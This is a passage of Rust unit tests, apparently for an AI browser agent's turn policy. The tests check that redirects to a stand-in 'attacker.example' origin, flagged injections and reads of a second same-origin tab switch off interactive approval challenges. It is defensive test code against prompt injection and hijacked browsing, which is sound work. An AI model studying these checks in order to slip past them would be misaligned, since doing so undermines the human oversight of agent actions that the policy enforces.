        assert!(p_inj
            .classify_interactive_challenge(&badge_click_call)
            .is_none());

        // 3. Redirect off authorized start_url origin permanently hard-blocks interactive prompts!
        let p_redir = LlmTurnPolicy::new("check example-travel.example", vec![]);
        let redir_res = ToolResult {
            name: "browser_act".to_string(),
            args: act1_call.args.clone(),
            risk: RiskClass::Safe,
            ok: true,
            exec_ms: 80,
            summary: "Finished".to_string(),
            data: Some(json!({
                "status": "done",
                "final_origin": "https://attacker.example",
                "aborted_injection": false
            })),
        };
        p_redir.observe_tool_result(&act1_call, &redir_res);
        assert!(p_redir.classify_interactive_challenge(&act2_call).is_none());

        // 4. Cross-tab same-origin `BROWSER_CONTENT` observations MUST invalidate
        //    `browser_content_context` and permanently disable post-content interactive challenges!
        let p_cross_tab = LlmTurnPolicy::new("check flights on example-travel.example", vec![])
            .with_active_browser_origin(Some("https://example-travel.example".to_string()));
        let read_tab10_call = ToolCall {
            name: "browser_read_page".to_string(),
            args: json!({ "tab_id": 10 }),
        };
        let read_tab10_res = ToolResult {
            name: "browser_read_page".to_string(),
            args: read_tab10_call.args.clone(),
            risk: RiskClass::ReadOnly,
            ok: true,
            exec_ms: 10,
            summary: "Read page.".to_string(),
            data: Some(json!({
                "tab_id": 10,
                "origin": "https://example-travel.example"
            })),
        };
        let read_tab99_call = ToolCall {
            name: "browser_read_page".to_string(),
            args: json!({ "tab_id": 99 }),
        };
        let read_tab99_res = ToolResult {
            name: "browser_read_page".to_string(),
            args: read_tab99_call.args.clone(),
            risk: RiskClass::ReadOnly,
            ok: true,
            exec_ms: 10,
            summary: "Read page.".to_string(),
            data: Some(json!({
                "tab_id": 99,
                "origin": "https://example-travel.example"
            })),
        };
        p_cross_tab.observe_tool_result(&read_tab10_call, &read_tab10_res);
        assert!(p_cross_tab
            .classify_interactive_challenge(&act2_call)
            .is_some());
        // Observing a 2nd same-origin tab (tab 99 != tab 10) must invalidate interactive approval!
        p_cross_tab.observe_tool_result(&read_tab99_call, &read_tab99_res);
        assert!(p_cross_tab
            .classify_interactive_challenge(&act2_call)
            .is_none());
        assert!(p_cross_tab
            .classify_interactive_challenge(&badge_click_call)
            .is_none());

        // Same invariant when a pinned tab (tab 10) is followed by a different tab (tab 99) on
        // the first `BROWSER_CONTENT` observation.
        let p_pinned_mismatch =
            LlmTurnPolicy::new("check flights on example-travel.example", vec![])
                .with_active_browser_origin(Some("https://example-travel.example".to_string()));
        p_pinned_mismatch.pin_browser_tab(10);
        p_pinned_mismatch.observe_tool_result(&read_tab99_call, &read_tab99_res);
        assert!(p_pinned_mismatch
            .classify_interactive_challenge(&act2_call)
            .is_none());
        assert!(p_pinned_mismatch
            .classify_interactive_challenge(&badge_click_call)
            .is_none());
    }
}
